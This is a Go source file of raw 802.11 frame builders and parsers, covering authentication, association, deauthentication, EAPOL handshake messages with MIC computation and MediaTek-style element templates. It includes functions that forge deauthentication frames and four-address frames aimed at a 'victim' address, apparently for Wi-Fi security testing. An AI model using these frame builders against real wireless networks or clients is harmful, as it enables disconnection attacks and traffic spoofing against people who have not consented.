package wpa

import (
	"bytes"
	"encoding/binary"
)

const (
	AKMOWE      = 18
	PmfCapable  = 0x0080
	PmfRequired = 0x00c0

	mtkRSNCapNone = 0
)

var (
	mtkLLCEAPOL = []byte{0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e}
	mtkRates    = []byte{
		0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24,
		0x32, 0x04, 0x30, 0x48, 0x60, 0x6c,
	}
	mtkHTCap    = []byte{0x2d, 0x1a, 0xef, 0x09, 0x17, 0xff, 0xff, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00}
	mtkExtCap   = []byte{0x7f, 0x08, 0x04, 0x00, 0x08, 0x00, 0x00, 0x00, 0x00, 0x40}
	mtkWMM      = []byte{0xdd, 0x07, 0x00, 0x50, 0xf2, 0x02, 0x00, 0x01, 0x00}
	mtkTail     = append(append(append([]byte{}, mtkHTCap...), mtkExtCap...), mtkWMM...)
	mtkWSCShort = []byte{0xdd, 0x0e, 0x00, 0x50, 0xf2, 0x04, 0x10, 0x4a, 0x00, 0x01, 0x10, 0x10, 0x3a, 0x00, 0x01, 0x01}
	mtkWSCLong  = []byte{0xdd, 0x1d, 0x00, 0x50, 0xf2, 0x04, 0x10, 0x4a, 0x00, 0x01, 0x10, 0x10, 0x3a, 0x00, 0x01, 0x00, 0x10, 0x08, 0x00, 0x02, 0x31, 0x48, 0x10, 0x47, 0x00, 0x10, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00}
)

func MTKRates() []byte { return append([]byte(nil), mtkRates...) }
func MTKTail() []byte  { return append([]byte(nil), mtkTail...) }
func MTKWSCShort() []byte {
	return append([]byte(nil), mtkWSCShort...)
}
func MTKWSCLong() []byte { return append([]byte(nil), mtkWSCLong...) }

func BuildRSNIECaps(akms []byte, caps uint16) []byte {
	body := make([]byte, 0, 4+4+4+2+4*len(akms)+2)
	body = binary.LittleEndian.AppendUint16(body, 1)
	body = append(body, 0x00, 0x0f, 0xac, CipherCCMP)
	body = binary.LittleEndian.AppendUint16(body, 1)
	body = append(body, 0x00, 0x0f, 0xac, CipherCCMP)
	body = binary.LittleEndian.AppendUint16(body, uint16(len(akms)))
	for _, akm := range akms {
		body = append(body, 0x00, 0x0f, 0xac, akm)
	}
	body = binary.LittleEndian.AppendUint16(body, caps)
	out := []byte{0x30, byte(len(body))}
	return append(out, body...)
}

func mtkHdr(fc uint16, a1, a2, a3 []byte, seq uint16) []byte {
	out := make([]byte, 0, 24)
	var fcBuf [2]byte
	binary.LittleEndian.PutUint16(fcBuf[:], fc)
	out = append(out, fcBuf[:]...)
	out = append(out, 0, 0)
	out = append(out, a1...)
	out = append(out, a2...)
	out = append(out, a3...)
	var seqBuf [2]byte
	binary.LittleEndian.PutUint16(seqBuf[:], (seq&0xfff)<<4)
	out = append(out, seqBuf[:]...)
	return out
}

func BuildAuthFrame(bssid, sta []byte, alg, tseq, status uint16, body []byte, seq uint16) []byte {
	out := mtkHdr(0x00b0, bssid, sta, bssid, seq)
	out = binary.LittleEndian.AppendUint16(out, alg)
	out = binary.LittleEndian.AppendUint16(out, tseq)
	out = binary.LittleEndian.AppendUint16(out, status)
	return append(out, body...)
}

func BuildAssocRequestRaw(bssid, sta, ssid, elements []byte, capability, listen, seq uint16) []byte {
	out := mtkHdr(0x0000, bssid, sta, bssid, seq)
	out = binary.LittleEndian.AppendUint16(out, capability)
	out = binary.LittleEndian.AppendUint16(out, listen)
	out = append(out, 0, byte(len(ssid)))
	out = append(out, ssid...)
	out = append(out, mtkRates...)
	return append(out, elements...)
}

func BuildActionFrame(bssid, sta []byte, category byte, body []byte, seq uint16) []byte {
	out := mtkHdr(0x00d0, bssid, sta, bssid, seq)
	out = append(out, category)
	return append(out, body...)
}

func BuildDeauthFrame(bssid, sta []byte, reason uint16, seq uint16) []byte {
	out := mtkHdr(0x00c0, bssid, sta, bssid, seq)
	return binary.LittleEndian.AppendUint16(out, reason)
}

func BuildDataToAP(bssid, sta, da []byte, etherType uint16, payload []byte, seq uint16) []byte {
	out := mtkHdr(0x0108, bssid, sta, da, seq)
	out = append(out, 0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00)
	out = append(out, byte(etherType>>8), byte(etherType))
	return append(out, payload...)
}

func BuildEAPOLStart(bssid, sta []byte, seq uint16) []byte {
	return BuildDataToAP(bssid, sta, bssid, 0x888e, []byte{2, 1, 0, 0}, seq)
}

func BuildEAPOLKeyPDU(info uint16, replay uint64, nonce, keyData, mic []byte) []byte {
	bodyLen := 95 + len(keyData)
	pdu := make([]byte, 4+bodyLen)
	pdu[0] = 1
	pdu[1] = 3
	binary.BigEndian.PutUint16(pdu[2:4], uint16(bodyLen))
	off := 4
	pdu[off] = 2
	off++
	binary.BigEndian.PutUint16(pdu[off:off+2], info)
	off += 2
	off += 2
	binary.BigEndian.PutUint64(pdu[off:off+8], replay)
	off += 8
	copy(pdu[off:off+32], nonce)
	off += 32
	off += 16
	off += 8
	off += 8
	copy(pdu[off:off+16], mic)
	off += 16
	binary.BigEndian.PutUint16(pdu[off:off+2], uint16(len(keyData)))
	off += 2
	copy(pdu[off:], keyData)
	return pdu
}

func BuildEAPOLM2Raw(replay uint64, snonce, keyData []byte, kck []byte) ([]byte, error) {
	pdu := BuildEAPOLKeyPDU(0x0108, replay, snonce, keyData, nil)
	var kckArr [16]byte
	copy(kckArr[:], kck)
	mic, err := EAPOLMIC(MICVersionAKMDefined, kckArr, pdu)
	if err != nil {
		return nil, err
	}
	copy(pdu[81:97], mic[:16])
	return pdu, nil
}

func BuildEAPOLM4Raw(replay uint64, kck []byte) ([]byte, error) {
	zero := make([]byte, 32)
	pdu := BuildEAPOLKeyPDU(0x0308, replay, zero, nil, nil)
	var kckArr [16]byte
	copy(kckArr[:], kck)
	mic, err := EAPOLMIC(MICVersionAKMDefined, kckArr, pdu)
	if err != nil {
		return nil, err
	}
	copy(pdu[81:97], mic[:16])
	return pdu, nil
}

type MtkEAPOLKey struct {
	Info       uint16
	Replay     uint64
	Nonce      [32]byte
	MIC        [16]byte
	KeyDataLen int
	Raw        []byte
}

func ParseEAPOLKeyFromFrame(frame []byte) (MtkEAPOLKey, bool) {
	var key MtkEAPOLKey
	if len(frame) < 24 || frame[0]&0x0c != 0x08 || frame[1]&0x40 != 0 {
		return key, false
	}
	limit := len(frame) - len(mtkLLCEAPOL)
	if limit > 40 {
		limit = 40
	}
	idx := -1
	for i := 24; i <= limit; i++ {
		if bytes.Equal(frame[i:i+len(mtkLLCEAPOL)], mtkLLCEAPOL) {
			idx = i
			break
		}
	}
	if idx < 0 {
		return key, false
	}
	e := frame[idx+8:]
	if len(e) < 99 || e[1] != 3 {
		return key, false
	}
	n := 4 + int(binary.BigEndian.Uint16(e[2:4]))
	key.Info = binary.BigEndian.Uint16(e[5:7])
	key.Replay = binary.BigEndian.Uint64(e[9:17])
	copy(key.Nonce[:], e[17:49])
	copy(key.MIC[:], e[81:97])
	key.KeyDataLen = int(binary.BigEndian.Uint16(e[97:99]))
	if n > len(e) {
		n = len(e)
	}
	key.Raw = append([]byte(nil), e[:n]...)
	return key, true
}

type MtkAuthFields struct {
	Algorithm   uint16
	Transaction uint16
	Status      uint16
}

func ParseAuthFields(frame []byte) (MtkAuthFields, bool) {
	var out MtkAuthFields
	if len(frame) < 30 || frame[0] != 0xb0 || frame[1]&0x40 != 0 {
		return out, false
	}
	out.Algorithm = binary.LittleEndian.Uint16(frame[24:26])
	out.Transaction = binary.LittleEndian.Uint16(frame[26:28])
	out.Status = binary.LittleEndian.Uint16(frame[28:30])
	return out, true
}

func ParseAssocRespFields(frame []byte) (status, aid uint16, ok bool) {
	if len(frame) < 30 || frame[0] != 0x10 || frame[1]&0x40 != 0 {
		return 0, 0, false
	}
	status = binary.LittleEndian.Uint16(frame[26:28])
	aid = binary.LittleEndian.Uint16(frame[28:30]) & 0x3fff
	return status, aid, true
}

func ParseReasonCode(frame []byte) (uint16, bool) {
	if len(frame) < 26 || (frame[0] != 0xc0 && frame[0] != 0xa0) {
		return 0, false
	}
	return binary.LittleEndian.Uint16(frame[24:26]), true
}

func ParseBeaconTSF(frame []byte) (uint64, bool) {
	if len(frame) < 32 || frame[0] != 0x80 {
		return 0, false
	}
	return binary.LittleEndian.Uint64(frame[24:32]), true
}

func IsUnencryptedDataFrame(frame []byte) bool {
	return len(frame) >= 24 && frame[0]&0x0c == 0x08 && frame[1]&0x40 == 0
}

func IsProtectedDataFrame(frame []byte) bool {
	return len(frame) >= 24 && frame[0]&0x0c == 0x08 && frame[1]&0x40 != 0
}

func IsMgmtFrame(frame []byte, subtype byte) bool {
	return len(frame) >= 24 && frame[0] == subtype<<4
}

func BuildFourAddressProtected(bssid, sta, victim []byte, seq uint16, tk []byte, pn uint64) ([]byte, error) {
	plain := append([]byte{0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0xb5}, 0, 0, 0, 0)
	header := make([]byte, 0, 24+6+2)
	header = append(header, 0x88, 0x43, 0, 0)
	header = append(header, bssid...)
	header = append(header, sta...)
	header = append(header, bssid...)
	header = binary.LittleEndian.AppendUint16(header, (seq&0xfff)<<4)
	header = append(header, victim...)
	header = append(header, 0, 0)
	return CCMPEncrypt(tk, header, plain, pn, 0)
}

func BuildFourAddressKeyless(bssid, sender, victim []byte, seq uint16) []byte {
	body := append([]byte{}, mtkLLCEAPOL...)
	body = append(body, 0x01, 0x01, 0x00, 0x00)
	body = append(body, make([]byte, 20)...)
	body = append(body, 0x88, 0x8e)
	out := []byte{0x88, 0x03, 0, 0}
	out = append(out, bssid...)
	out = append(out, sender...)
	out = append(out, bssid...)
	out = binary.LittleEndian.AppendUint16(out, (seq&0xfff)<<4)
	out = append(out, victim...)
	out = append(out, 0, 0)
	return append(out, body...)
}

func BuildProtectedDataHeader(bssid, sta, da []byte, seq uint16) []byte {
	return mtkHdr(0x4108, bssid, sta, da, seq)
}
